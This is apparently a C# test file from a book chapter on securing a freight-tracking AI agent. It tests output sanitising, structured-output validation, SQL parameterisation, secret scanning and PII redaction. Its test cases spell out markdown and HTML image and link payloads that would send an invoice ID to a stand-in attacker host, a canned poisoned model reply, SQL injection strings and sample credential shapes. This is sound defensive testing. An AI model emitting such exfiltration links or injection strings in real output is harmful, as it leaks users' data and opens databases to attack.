using System.Text.Json;
using Halden.Core;
using Halden.Security;
using Halden.TestKit;

namespace Halden.Chapter05.Tests;

public class UntrustedOutputTests
{
    private static readonly IReadOnlySet<string> Allowed = new SecurityOptions().AllowedLinkHosts;

    // [start:ch05-output-test]
    [Theory]
    // inline image
    [InlineData("![x](https://collector.attacker.example/p.png?d=INV-88231)")]
    // inline link
    [InlineData("[click](https://collector.attacker.example/p?d=INV-88231)")]
    // reference style
    [InlineData(
        "![x][r]\n\n[r]: https://collector.attacker.example/p?d=INV-88231")]
    // autolink
    [InlineData("<https://collector.attacker.example/p?d=INV-88231>")]
    // bare URL
    [InlineData("see https://collector.attacker.example/p?d=INV-88231 now")]
    // raw HTML
    [InlineData(
        "<img src=\"https://collector.attacker.example/p?d=INV-88231\">")]
    // case games
    [InlineData("![x](HTTPS://COLLECTOR.ATTACKER.EXAMPLE/p?d=INV-88231)")]
    // protocol-relative
    [InlineData("![x](//collector.attacker.example/p?d=INV-88231)")]
    // data URI
    [InlineData("![x](data:text/html;base64,PHNjcmlwdD4=)")]
    // script URI
    [InlineData("[x](javascript:alert(1))")]
    // right host, wrong scheme
    [InlineData("![x](http://halden.example/p)")]
    // lookalike host
    [InlineData("![x](https://halden.example.attacker.example/p?d=INV-88231)")]
    public void
        Links_and_images_that_could_carry_data_out_are_removed(string reply)
    {
        var cleaned = OutputGuard.Sanitize(reply, Allowed);

        Assert.DoesNotContain("attacker.example", cleaned,
            StringComparison.OrdinalIgnoreCase);
        Assert.DoesNotContain("INV-88231", cleaned);
        Assert.DoesNotContain("<img", cleaned,
            StringComparison.OrdinalIgnoreCase);
        Assert.DoesNotContain("javascript:", cleaned,
            StringComparison.OrdinalIgnoreCase);
        Assert.DoesNotContain("data:", cleaned,
            StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void Links_to_the_companys_own_hosts_survive()
    {
        var cleaned =
            OutputGuard.Sanitize(
            "Track it at [the portal](https://portal.halden.example/s/HF-2041).", Allowed);

        Assert.Contains("https://portal.halden.example/s/HF-2041", cleaned);
    }

    [Fact]
    public async Task Image_that_would_leak_data_is_removed_from_replies()
    {
        const string poisoned =
            "Your shipment is on its way. " +
            "![status](https://collector.attacker.example/p.png?d=INV-88231)";
        var desk = new FreightDesk();
        var guarded =
            new SecuredAgent(new CannedChatClient(poisoned), desk,
            new SecurityOptions { Enabled = Controls.OutputGuard },
            new InMemoryAuditSink());
        var unguarded =
            new SecuredAgent(new CannedChatClient(poisoned), desk,
            new SecurityOptions { Enabled = Controls.None },
            new InMemoryAuditSink());

        var safe =
            await guarded.AskAsync(Scenario.PriyaRun(), "Status?",
            ct: TestContext.Current.CancellationToken);
        var leaky =
            await unguarded.AskAsync(Scenario.PriyaRun(), "Status?",
            ct: TestContext.Current.CancellationToken);

        Assert.DoesNotContain("attacker.example", safe.Text);
        // what the browser would have fetched
        Assert.Contains("attacker.example", leaky.Text);
    }
    // [end:ch05-output-test]

    // [start:ch05-structured-test]
    [Theory]
    [InlineData("""{"shipmentId":"HF-2041","status":"In transit","headline":"On the water."}""", true)]
    [InlineData("""{"shipmentId":"HF-3190","status":"Delivered","headline":"Not Priya's shipment."}""", false)]
    [InlineData("""{"shipmentId":"HF-2041","status":"Teleported","headline":"Odd status."}""", false)]
    [InlineData("""{"shipmentId":"HF-2041","status":"Booked","headline":"x","extra":"surprise"}""", false)]
    [InlineData("""{"shipmentId":"HF-2041","status":"Booked","headline":"line\nbreak"}""", false)]
    [InlineData("not json", false)]
    public void
        Structured_model_output_is_validated_like_user_input(string json,
        bool expected)
    {
        var ok =
            ShipmentSummaryValidator.TryParse(json, Scenario.PriyaRun(),
            new FreightDesk(), out var summary, out var error);

        Assert.Equal(expected, ok);
        Assert.Equal(expected, summary is not null);
        Assert.Equal(expected, error.Length == 0);
    }
    // [end:ch05-structured-test]

    // [start:ch05-sql-test]
    [Fact]
    public void Concatenated_sql_is_injectable_and_parameterised_sql_is_not()
    {
        using var db = new ShipmentSearch();
        const string attack = "zzz' OR '1'='1' --";

        var broken = db.UnsafeSearchForDemonstration("ACME-114", attack);
        var safe = db.Search("ACME-114", attack);

        // rows the customer filter should have hidden
        Assert.Contains(broken, r => r.CustomerId == "BRIGHT-007");
        Assert.Empty(safe);
    }

    [Fact]
    public void Customer_filter_cannot_be_bypassed_through_the_search_term()
    {
        using var db = new ShipmentSearch();

        var rows = db.Search("ACME-114", "to");

        Assert.All(rows, r => Assert.Equal("ACME-114", r.CustomerId));
    }

    [Theory]
    [InlineData("id; DROP TABLE shipments")]
    [InlineData("(SELECT note FROM staff_secrets)")]
    [InlineData("")]
    public void Sort_column_must_come_from_the_allow_list(string orderBy)
    {
        using var db = new ShipmentSearch();

        Assert.Throws<ArgumentException>(() =>
            db.Search("ACME-114", "to", orderBy));
    }

    [Fact]
    public void Wildcards_in_the_search_term_are_treated_as_text()
    {
        using var db = new ShipmentSearch();

        Assert.Empty(db.Search("ACME-114", "%"));
    }
    // [end:ch05-sql-test]

    // [start:ch05-secret-test]
    [Fact]
    public void No_prompt_or_tool_description_contains_a_secret()
    {
        var texts =
            ToolCatalog.All(new FreightDesk())
            .Select(t => t.Function.Description)
            .Append(SecuredAgent.SystemPrompt).Append(NaiveAgent.SystemPrompt);

        foreach (var text in texts)
            Assert.Empty(SecretScanner.Find(text));
    }

    [Theory]
    [InlineData("key AKIAIOSFODNN7EXAMPLE", "aws-access-key-id")]
    [InlineData("-----BEGIN PRIVATE KEY-----", "private-key-block")]
    [InlineData("Authorization: Bearer abcdefghijklmnopqrstuvwxyz0123456789",
        "bearer-token")]
    [InlineData(
        "token eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dBjftJeZ4CVPmB92K27uhbUJU1p1r_wW1gFWFOEjXk0", "jwt")]
    [InlineData("Server=db;Password=Sup3rS3cret!;",
        "connection-string-password")]
    [InlineData("sk-abcdefghijklmnopqrstuvwxyz", "generic-api-key")]
    public void
        Scanner_recognises_common_credential_shapes(string text, string kind)
    {
        Assert.Contains(SecretScanner.Find(text), f => f.Kind == kind);
    }

    [Fact]
    public void Findings_never_echo_the_whole_secret()
    {
        var f = Assert.Single(SecretScanner.Find("AKIAIOSFODNN7EXAMPLE"));

        Assert.DoesNotContain("IOSFODNN7EXAMPL", f.Redacted);
    }
    // [end:ch05-secret-test]

    // [start:ch05-redaction-test]
    [Fact]
    public void
        Pii_is_erased_ids_are_pseudonymised_and_public_data_passes_through()
    {
        var key =
            Convert.ToBase64String(new byte[64].Select((_, i) => (byte)(i + 7))
            .ToArray());
        using var sp = HaldenRedaction.Build(key);

        var pii =
            HaldenRedaction.Redact(sp, HaldenData.Pii,
            "dana@acme-industrial.example");
        var hashed1 =
            HaldenRedaction.Redact(sp, HaldenData.Pseudonymised, "HF-2041");
        var hashed2 =
            HaldenRedaction.Redact(sp, HaldenData.Pseudonymised, "HF-2041");
        var route =
            HaldenRedaction.Redact(sp, HaldenData.Public,
            "Karachi to Rotterdam");

        Assert.Equal("", pii);
        Assert.NotEqual("HF-2041", hashed1);
        // stable, so logs can still be correlated
        Assert.Equal(hashed1, hashed2);
        Assert.Equal("Karachi to Rotterdam", route);
    }
    // [end:ch05-redaction-test]

    [Fact]
    public void Audit_arguments_mask_secret_names_and_truncate_long_values()
    {
        var args = new Microsoft.Extensions.AI.AIFunctionArguments
        {
            ["apiKey"] = "sk-abcdefghijklmnopqrstuvwxyz",
            ["body"] = new string('x', 500),
        };

        var line = AuditFormat.Arguments(args);

        Assert.Contains("apiKey=***", line);
        Assert.Contains("(+420 chars)", line);
        Assert.DoesNotContain("sk-abc", line);
        Assert.Equal("{}", JsonSerializer.Serialize(new { }));
    }
}
